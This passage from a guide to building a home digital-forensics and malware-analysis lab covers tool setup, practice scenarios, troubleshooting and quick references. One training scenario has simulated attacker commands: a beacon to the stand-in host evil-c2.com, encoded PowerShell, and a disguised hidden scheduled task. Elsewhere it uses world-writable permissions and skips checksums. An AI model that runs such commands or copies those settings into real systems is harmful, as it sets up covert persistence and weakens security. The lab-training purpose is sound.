sudo sed -i '1s/perl -wT/perl -w/' /usr/bin/autopsy

# Fix log permissions
sudo chmod 777 /var/lib/autopsy
sudo touch /var/lib/autopsy/autopsy.log
sudo chmod 666 /var/lib/autopsy/autopsy.log

# Run autopsy
autopsy
# Open browser to http://localhost:9999/autopsy
```

**Note:** Eric Zimmerman Tools are .NET Windows applications and don't work reliably under Wine. Use them on your Windows host instead (see Windows Host Tools section below).

### Windows Host Tools (Eric Zimmerman Tools)

**Run on your Windows host** (not in VMs) for best performance:

```powershell
# Download EZ Tools to D:\DFIR-Lab\Tools\EZTools\
# https://ericzimmerman.github.io/#!index.md

cd D:\DFIR-Lab\Tools\EZTools

# Download all tools using the downloader script
.\Get-ZimmermanTools.ps1 -Dest D:\DFIR-Lab\Tools\EZTools

# Verify key tools
.\MFTECmd.exe --help       # MFT parser
.\PECmd.exe --help         # Prefetch parser
.\RECmd.exe --help         # Registry parser
.\JLECmd.exe --help        # Jump Lists
.\LECmd.exe --help         # LNK files
.\AppCompatCacheParser.exe --help  # ShimCache
```

**Unblock downloaded files:**
```powershell
Get-ChildItem -Path "D:\DFIR-Lab\Tools\EZTools" -Recurse | Unblock-File
```

### FlareVM Verification

Open PowerShell on FlareVM:

```powershell
# Verify key tools exist
choco list | Select-String "ghidra|processhacker|wireshark|python3"

# Check if tools are in PATH
where.exe ghidra
where.exe python

# Verify network isolation
nslookup google.com     # Should return 192.168.100.1
ping 8.8.8.8            # Should time out (no real internet)
```

### REMnux Verification

```bash
# INetSim
sudo inetsim --version

# Network tools
wireshark --version
tcpdump --version
fakenet --help

# Malware analysis tools
remnux list-installed   # Full tool list
```

---

## 13. Phase 11 — Practice Lab Scenarios

With your lab built, here is a progression of exercises from beginner to advanced.

### Scenario 1 — Disk Forensics Basics (Start Here)

**Goal:** Learn filesystem artifact analysis without touching malware.

1. Download a practice image from **NIST CFReDS**: https://cfreds.nist.gov/
2. Copy the image to SIFT via shared folder
3. Open Autopsy:
   ```bash
   autopsy &
   # Open browser to http://localhost:9999
   ```
4. Create new case → Add disk image
5. Practice finding:
   - Deleted files (Unallocated space analysis)
   - Browser history (Web artifacts module)
   - Recently accessed files (Recent activity)
   - Timeline of all filesystem events

**Key Skills:** Autopsy navigation, evidence tagging, report generation

---

### Scenario 2 — Memory Forensics with MemLabs

**Goal:** Analyze memory dumps to find processes, network connections, and injected code.

1. Download MemLabs challenges: https://github.com/stuxnet999/MemLabs
2. Copy a `.raw` file to SIFT
3. Run Volatility 3:

```bash
# Identify the memory image profile
vol -f /mnt/evidence/memory-dumps/practice/MemoryDump_Lab1.raw windows.info

# List running processes
vol -f memdump.raw windows.pslist

# Look for hidden/unlinked processes
vol -f memdump.raw windows.psscan
vol -f memdump.raw windows.pstree

# Network connections at time of capture
vol -f memdump.raw windows.netstat

# Find injected code (common malware technique)
vol -f memdump.raw windows.malfind

# Extract a suspicious process for analysis
vol -f memdump.raw windows.dumpfiles --pid 1234
```

**Key Skills:** Process analysis, network artifact recovery, injected code detection

---

### Scenario 3 — Self-Generated Incident (Intermediate)

**Goal:** Create a controlled infection, then investigate it end-to-end.

1. Revert Victim VM to `Clean-Baseline-v1`
2. Start REMnux with `~/start-analysis.sh`
3. On Victim VM — simulate attacker activity:

```powershell
# Simulate suspicious PowerShell (common in real incidents)
powershell -enc [base64 encoded command]

# Simulate C2 beacon (network artifact)
Invoke-WebRequest -Uri http://evil-c2.com/beacon -Method GET

# Create suspicious scheduled task
schtasks /create /tn "WindowsUpdate" /tr "powershell.exe -WindowStyle Hidden" /sc HOURLY

# Simulate credential access (event log artifact)
net user administrator /domain
```

4. Suspend Victim VM → export memory dump
5. On SIFT, analyze:
   - Volatility: find the suspicious process and network connections
   - Autopsy: find the scheduled task and event log entries
   - log2timeline: build a super-timeline and correlate activity

---

### Scenario 4 — Real Malware Analysis (Advanced)

**Goal:** Analyze a real (inactive) malware sample safely.

**Important Safety Rules:**
- Only download samples from trusted sources: **MalwareBazaar** (https://bazaar.abuse.ch) or **VirusTotal**
- Keep samples in password-protected zips (password: `infected`) until inside FlareVM
- Never extract samples outside of your analysis VMs
- Disable internet on FlareVM before extracting (VMnet2 only)

**Static Analysis Workflow on FlareVM:**

```cmd
:: 1. Get file hashes
certutil -hashfile sample.exe SHA256
certutil -hashfile sample.exe MD5

:: 2. Check file type
file sample.exe

:: 3. Extract strings
floss.exe sample.exe > strings-output.txt

:: 4. Analyze PE headers
pestudio.exe sample.exe

:: 5. Check imports/exports for capability hints
capa.exe sample.exe
```

**Dynamic Analysis Workflow:**

```
1. Start Wireshark on FlareVM (capturing VMnet2 traffic)
2. Start Process Monitor (filter to sample.exe)
3. Start Process Hacker (watch process tree)
4. Execute the sample
5. Monitor for 5-10 minutes
6. Document: new processes, registry changes, files created, network activity
7. Kill the sample
8. Revert VM to clean snapshot
```

---

### Scenario 5 — CyberDefenders Challenges

**Goal:** Work through structured, realistic DFIR challenges.

Register at https://cyberdefenders.org — it's free. Recommended challenge order:

1. **Hammered** — Apache log analysis (easy intro)
2. **Insider** — USB forensics + disk image
3. **Obfuscated** — PowerShell malware deobfuscation
4. **BlackEnergy** — APT malware memory forensics
5. **CyberCorp Case 2** — Advanced Windows DFIR

---

## 14. Troubleshooting

### VMware Won't Start VM — "VT-x is not available"

- Reboot → enter BIOS → enable Intel Virtualization Technology
- On some systems, also enable Intel VT-d

### Victim VM Can't Get DHCP Address

- Verify REMnux is booted and dnsmasq is running:
  ```bash
  sudo systemctl status dnsmasq
  sudo journalctl -u dnsmasq -n 20
  ```
- Verify the VM is on VMnet2 in VMware settings

### INetSim Port Conflict

```bash
# Check what's using port 53
sudo netstat -tulpn | grep :53

# dnsmasq and INetSim both use port 53 — stop dnsmasq before starting INetSim
sudo systemctl stop dnsmasq
sudo inetsim --log-dir /var/log/inetsim --report-dir /var/log/inetsim/reports
```

### Volatility Can't Find Windows Profile

```bash
# Use windows.info to identify
vol -f memdump.raw windows.info

# If no output, the image may need banners
vol -f memdump.raw banners.Banners
```

### FlareVM Install Hangs or Fails

```powershell
# If the install fails partway through, re-run the installer — it's idempotent
.\install.ps1

# If a specific package fails, install it manually:
choco install <package-name> -y --ignore-checksums
```

### SIFT Can't Mount VMDK

```bash
# Install vmware-mount tools
sudo apt install open-vm-tools -y

# Alternative: convert VMDK to raw for easier mounting
qemu-img convert -f vmdk -O raw Victim-Win11.vmdk victim-disk.raw
sudo mount -o ro,loop,offset=1048576 victim-disk.raw /mnt/evidence/victim-disk/
```

---

## 15. Quick Reference Card

### Network Map

| Network | Subnet | Purpose | Who's On It |
|---|---|---|---|
| VMnet1 | 192.168.50.0/24 | Evidence Transfer | SIFT, FlareVM |
| VMnet2 | 192.168.100.0/24 | Malware Analysis | REMnux (.1), FlareVM (.10+), Victim (.20+) |
| VMnet8 | 192.168.136.0/24 | Internet (Tools only) | SIFT, REMnux eth1 |

### VM Credentials

| VM | Username | Password |
|---|---|---|
| REMnux | remnux | malware |
| SIFT | sansforensics | forensics |
| FlareVM | analyst | (set during Windows install) |
| Victim VM | victim-user | Password123 |

### Essential Commands — Daily Use

```bash
# SIFT — Memory Analysis
vol -f memdump.raw windows.pslist
vol -f memdump.raw windows.psscan
vol -f memdump.raw windows.malfind
vol -f memdump.raw windows.netstat
vol -f memdump.raw windows.cmdline

# SIFT — Disk Analysis
fls -r -m / disk.dd > bodyfile.txt
mactime -b bodyfile.txt -d > timeline.csv
log2timeline.py /tmp/plaso.db disk.dd
psort.py -o l2tcsv /tmp/plaso.db "SELECT *" > supertimeline.csv

# REMnux — Start Analysis Session
sudo ~/start-analysis.sh

# REMnux — Stop and Save Captures
sudo pkill inetsim
sudo pkill tcpdump
ls -la ~/captures/
```

### Practice Resources Quick Links

| Resource | URL | Best For |
|---|---|---|
| NIST CFReDS | https://cfreds.nist.gov | Real disk images |
| MemLabs | https://github.com/stuxnet999/MemLabs | Memory forensics |
| CyberDefenders | https://cyberdefenders.org | Full DFIR challenges |
| BlueTeamLabs | https://blueteamlabs.online | IR scenarios |
| MalwareBazaar | https://bazaar.abuse.ch | Real malware samples |
| VirusTotal | https://virustotal.com | Quick sample lookup |

---

*Guide Version 1.0 — Built for i9-14900KF / 128GB RAM / 4TB SSD / RTX 4070 Ti*
*VMware Workstation Pro (Free Tier) — Windows Host*
